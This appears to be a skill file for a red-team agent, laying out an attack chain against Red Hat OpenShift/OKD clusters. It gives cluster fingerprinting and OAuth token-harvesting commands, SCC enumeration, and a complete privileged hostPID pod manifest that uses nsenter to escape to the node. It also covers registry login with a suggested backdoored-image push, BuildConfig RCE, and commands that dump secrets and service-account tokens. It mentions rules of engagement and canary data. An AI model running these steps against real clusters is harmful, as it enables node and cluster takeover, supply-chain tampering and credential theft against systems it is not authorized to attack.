---
name: hunt-openshift
description: Red Hat OpenShift (OCP) / OKD red-team attack chain — Kubernetes with an OAuth layer, Routes, and SecurityContextConstraints (SCC). Covers cluster fingerprinting (console/oauth routes, /version/openshift, route.openshift.io API), the OAuth server surface (identity providers, `oc login`, token request), anonymous/over-permissive API access, self-provisioner project creation, SCC-based privilege escalation (anyuid/privileged -> privileged pod -> node escape), exposed integrated image registry, BuildConfig / Source-to-Image (S2I) RCE, Route/service exposure, and SA-token/secret abuse. OpenShift IS Kubernetes underneath — chain into hunt-k8s / container-escape. Use when recon shows `*.apps.<cluster>` routes, `console-openshift-console`, `oauth-openshift`, the `oc` CLI, or a k8s cluster identifying as OpenShift/OKD.
sources: openshift-docs, red-hat-security, kubernetes-docs, hunt-k8s, container-escape-research
report_count: 0
focus_aliases: openshift, ocp, okd
chip_axis: tech
chip_label: OpenShift
chip_value: openshift
chip_modes: redteam
---

## Crown Jewel Targets

OpenShift is Kubernetes plus an OAuth server, Routes (external ingress), and SCCs (pod-security policy). The plane-specific crown jewels — beyond generic K8s — are: **self-provisioner** (any authenticated user can create projects), a **permissive SCC** (`anyuid`/`privileged`) bound to a broad group (→ privileged pod → node/cluster takeover), the **integrated image registry** (pull every project's images + build secrets), and **BuildConfig/S2I** custom builds (RCE on build nodes).

**Highest-value objectives:**
- A **privileged/anyuid SCC** reachable by your identity → run a hostPath/privileged pod → escape to the node → cluster-admin.
- **cluster-admin** or a broadly-bound `ClusterRoleBinding` → full cluster.
- **Integrated registry** access → pull images, extract embedded secrets, push a backdoored image referenced by a Deployment.
- The **OAuth server** misconfigured (weak IdP, exposed) → obtain valid tokens.

## Fingerprint — is this OpenShift (not vanilla K8s)?

```bash
# External routes (the giveaway)
#   https://console-openshift-console.apps.<cluster-domain>/     (web console)
#   https://oauth-openshift.apps.<cluster-domain>/oauth/authorize (OAuth server)
curl -sk https://api.<cluster>:6443/version/openshift            # OpenShift version (vs plain /version)
curl -sk https://api.<cluster>:6443/apis/route.openshift.io/v1   # OpenShift-only API group
curl -sk https://api.<cluster>:6443/apis/security.openshift.io/v1 # SCC API group
oc version   # client; `oc` == kubectl + OpenShift extensions
```
Signals: `*.apps.<domain>` wildcard routes, `console-openshift-console`, `oauth-openshift`, API groups `route.openshift.io` / `security.openshift.io` / `build.openshift.io` / `image.openshift.io`, `X-OpenShift-*` headers, `oc` CLI in docs.

## OAuth Server & Authentication

```bash
# Discover identity providers + token endpoint
curl -sk https://oauth-openshift.apps.<cluster>/.well-known/oauth-authorization-server | jq
# Request a token interactively (htpasswd/LDAP IdP)
oc login https://api.<cluster>:6443 -u <user> -p <pass>
# Grab the API token for reuse
oc whoami -t
```
- Enumerate configured IdPs (`htpasswd`, `LDAP`, `OIDC`, `Google`, `Keycloak`) — weak/default htpasswd creds, LDAP anon bind, or a permissive OIDC are the way in.
- The OAuth route is often internet-exposed; password attacks here are noisy (respect anti-bruteforce limits).

## Anonymous / Over-Permissive API

```bash
# What can the anonymous/authenticated user do?
oc auth can-i --list --as=system:anonymous
oc auth can-i --list                     # as your (possibly low-priv) user
oc auth can-i create projectrequests     # self-provisioner?
# The classic: self-provisioner clusterrole bound to system:authenticated:oauth
oc get clusterrolebinding self-provisioners -o yaml
```
- **self-provisioner** (default): any authenticated user can `oc new-project` → a namespace they own → deploy pods (foothold for SCC/escape testing).
- Over-permissive `system:anonymous`/`system:authenticated` bindings = read secrets, list nodes, etc.

## SecurityContextConstraints (SCC) — the OpenShift privesc engine

SCC is OpenShift's gate on what a pod may do (equivalent to PodSecurity). A permissive SCC reachable by your identity is the privilege-escalation path.

```bash
oc get scc                               # list SCCs (restricted, anyuid, privileged, hostaccess...)
oc adm policy who-can use scc privileged  # who can run privileged pods
oc get scc privileged -o yaml            # allowPrivilegedContainer, allowHostDirVolumePlugin, runAsUser
# If you can use `privileged` or `hostaccess`/`anyuid`: run an escape pod
```
```yaml
# node-escape pod (needs privileged/hostaccess SCC) -> chroot the host
apiVersion: v1
kind: Pod
metadata: { name: pwn }
spec:
  hostPID: true
  containers:
  - name: pwn
    image: registry.access.redhat.com/ubi9/ubi
    securityContext: { privileged: true }
    command: ["nsenter","--target","1","--mount","--uts","--ipc","--net","--pid","--","bash"]
    volumeMounts: [{ name: host, mountPath: /host }]
  volumes: [{ name: host, hostPath: { path: / } }]
```
A privileged pod on a node = read every pod's SA token / secrets on that node → pivot to cluster-admin. Chain into `container-escape` / `hunt-k8s`.

## Integrated Image Registry, Builds & Routes

```bash
# Registry route (pull images from any project you can read)
oc registry info
oc get route -n openshift-image-registry
podman login -u $(oc whoami) -p $(oc whoami -t) default-route-openshift-image-registry.apps.<cluster>
# Enumerate all externally-exposed services
oc get routes -A -o wide                 # Route = external ingress; find admin/debug UIs
# BuildConfig / S2I = RCE on build pods if you can create/trigger builds
oc get bc -A ; oc get is -A              # BuildConfigs / ImageStreams
```
- **Registry**: pull images → `docker history` / layer-scan for embedded secrets; push a backdoored tag referenced by a Deployment (supply-chain-in-cluster).
- **BuildConfig / Source-to-Image**: a custom-strategy build or a Dockerfile you control runs on a build pod → RCE + build-time secret theft.
- **Routes**: `oc get routes -A` maps EVERY externally-reachable service — frequently an internal admin/monitoring UI (Grafana, Kiali, Prometheus, argocd) exposed without auth.

## Secrets & SA Tokens (K8s-common)
```bash
oc get secrets -A | grep -iE 'token|dockercfg|kubeconfig|tls|password'
oc get secrets -A -o json | jq -r '.items[]|select(.type=="kubernetes.io/service-account-token")|.metadata.name'
# Mounted SA token inside any pod you control:
cat /var/run/secrets/kubernetes.io/serviceaccount/token   # -> reuse against the API
```

## Validation Discipline (before you report)
- SCC privesc = actually run the privileged/escape pod and show host access (e.g. read `/host/etc/shadow` or another pod's SA token). Merely being ABLE per `who-can` is `confirmed`; a spawned escape pod reading node data is `exploited`.
- Registry access = show an image pulled + a secret extracted (redacted). Route exposure = show the unauthenticated internal UI reached.
- CANARY/marker data only; never destroy workloads. Chain node/cluster takeover into `post-exploitation` under RoE.

## Related Skills & Chains
- **`hunt-k8s`** — OpenShift IS Kubernetes: kubelet/etcd/API/SA-token/RBAC techniques all apply on top of this OpenShift-specific layer.
- **`container-escape`** — the privileged-pod → node-escape mechanics (runc/Leaky Vessels, hostPath, nsenter).
- **`cloud-k8s` / `cloud-iam-deep`** — managed OpenShift (ROSA/ARO) exposes cloud IAM via node/SA metadata; pivot cluster→cloud.
- **`hunt-cicd`** — Argo CD/Tekton on OpenShift are GitOps deploy engines with cluster creds (see hunt-cicd Phase 7).
- **`hunt-source-leak`** — Routes and registry frequently leak internal service topology + secrets.
